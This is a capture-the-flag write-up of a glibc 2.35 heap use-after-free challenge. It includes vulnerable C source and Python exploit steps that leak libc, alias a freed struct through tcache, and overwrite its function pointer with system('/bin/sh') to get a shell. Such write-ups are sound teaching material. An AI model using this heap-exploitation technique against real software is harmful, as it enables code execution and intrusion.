---
title: 'Saint Vespers and the Cooper Choir — UAF on 2.35 with no hooks to cry to'
date: 2026-09-15
summary: 'CSAW pwn on glibc 2.35, source provided. A choir manager that frees a struct, writes to it anyway, and lets you "restore" the dangling slot. No __free_hook on 2.35 — so alias the freed struct as a fresh allocation and overwrite its own sing() function pointer with system.'
platform: CSAW CTF 2026 Quals
category: pwn
difficulty: hard
tags: [pwn, heap, use-after-free, glibc-235, tcache, function-pointer, source-provided]
---

> [!NOTE]
> This one ships with `vespers.c`, which is both a gift and a trap. A gift because you can read the bug instead of guessing it. A trap because glibc **2.35** means `__free_hook`/`__malloc_hook` are gone, so the muscle-memory "poison tcache → hook → win" play from the 2.31 challenges is dead on arrival. You have to actually aim at something in the program. Rude.

## The bug, in the source, in broad daylight

The `chorister` struct is a textbook function-pointer-over-heap object:

```c
typedef struct chorister {
    char  name[NAME_SIZE];
    void (*sing)(struct chorister *self);   // <- the prize
    char  *transcript;
    size_t transcript_len;
    int    active;
} chorister_t;
```

And the "retire" (free) path does this:

```c
if (c->transcript) free(c->transcript);
free(c);
c->active = 0;        // <-- write to c AFTER free(c). hello.
```

It frees the struct and then **writes to it**. The pointer is never nulled, and there's a `restore` command that flips `active` back on for a dangling slot. So the program is handing you a use-after-free *and* a button labelled "please revive the corpse." I did not have to find the bug. The bug found me and introduced itself.

If I can get a freed `chorister` struct re-handed-out as some *other* allocation I control, I overwrite `sing` with `system` and `name` with `/bin/sh`. Then `perform()` calls `choir[i]->sing(choir[i])`, where the argument is the struct, which starts with `/bin/sh`. Same punchline as every heap chall, still undefeated.

## Step 1 — libc leak (you already know this song)

Big transcript → unsorted bin on free → UAF read. `restore(0)` revives the dangling slot so `recite` (view) will dump its now-freed transcript, which starts with a `main_arena` pointer.

```python
recruit(b'leaker', 0, 0x500, b'L'*8)   # struct(0x60) + transcript(0x510)
recruit(b'guard',  0, 0x18,  b'G'*8)   # keep the big one off the top chunk
retire(0)                               # free transcript (unsorted) + struct (tcache)
restore(0)                              # UAF: revive dangling slot 0
recite(0)                               # dump freed transcript -> fd = main_arena+0x60
leak = u64(io.recv(8))
libc.address = leak - 0x21ace0
```

## Step 2 — alias a freed struct as a new transcript

This is the part that makes 2.35 fun instead of free. When `retire` runs it frees the transcript into `tcache[0x20]` and the struct into `tcache[0x60]`. If I then `recruit` a *new* chorister whose transcript is `0x58` bytes (lands in `0x60`), the allocator's internal dance is:

1. `malloc(sizeof chorister)` → pops a `0x60` chunk for the new struct.
2. `malloc(0x58)` for the new transcript → pops the **next** `0x60` chunk… which is the **old, dangling struct of slot 0**.
3. `read_exact()` then writes *my bytes* straight over slot 0's struct.

So I line up `tcache[0x60] = [freshStruct -> oldSlot0Struct]` and let the second malloc drop my controlled write right on top of the still-referenced `choir[0]`:

```python
recruit(b'aliasA', 0, 0x18, b'A'*8)    # free list prep
retire(2)                               # tcache[0x60] = [structA -> slot0Struct]

payload  = b'/bin/sh\x00'.ljust(0x38, b'\x00')  # name[] -> becomes rdi for system
payload += p64(libc.sym.system)                 # +0x38  sing  = system
payload += p64(libc.address + 0x1d8678)         # +0x40  transcript (keep it sane)
payload += p64(0x18)                            # +0x48  transcript_len
payload += p32(1)                               # +0x50  active = 1
recruit(b'weapon', 0, 0x58, payload)   # the 0x58 transcript lands on choir[0]
```

Now `choir[0].name == "/bin/sh"`, `choir[0].sing == system`, `active == 1`. The struct is a loaded crossbow pointed at a shell.

> [!TIP]
> Offsets inside the struct are a thing you *count*, not vibe. `name` is at `+0x00`, `sing` at `+0x38`, and because `system`'s first argument (`rdi`) is the `self` pointer — which is the struct — the string has to live at offset 0. Get the padding wrong by 8 bytes and you call `system` on garbage. The source is right there; count twice, exploit once.

## Step 3 — perform

```python
perform()   # calls choir[0]->sing(choir[0]) == system("/bin/sh")
```

![vespers exploit: unsorted-bin leak, struct aliasing, and a local shell on glibc 2.35](./images/vespers/vespers-shell.png)

Leak resolves, the aliased struct gets its function pointer rewritten, `perform()` sings exactly one note, and it's `/bin/sh`. Run locally under the bundled `ld-2.35.so` + `libc.so_3.6` so the offsets are byte-exact; flip to `remote()` for the real flag.

> [!NOTE]
> **The actual lesson of 2.35:** when they take your hooks away, the exploit has to point at something the *program itself* calls — here, a function pointer living inside a heap object. Which honestly makes it a cleaner challenge than the 2.31 ones: no "well glibc has this convenient hook" shortcut, just "the program trusts a pointer it shouldn't, and I own the bytes behind it." Use-after-free never goes out of style. They just keep moving where the shiny finish line is.
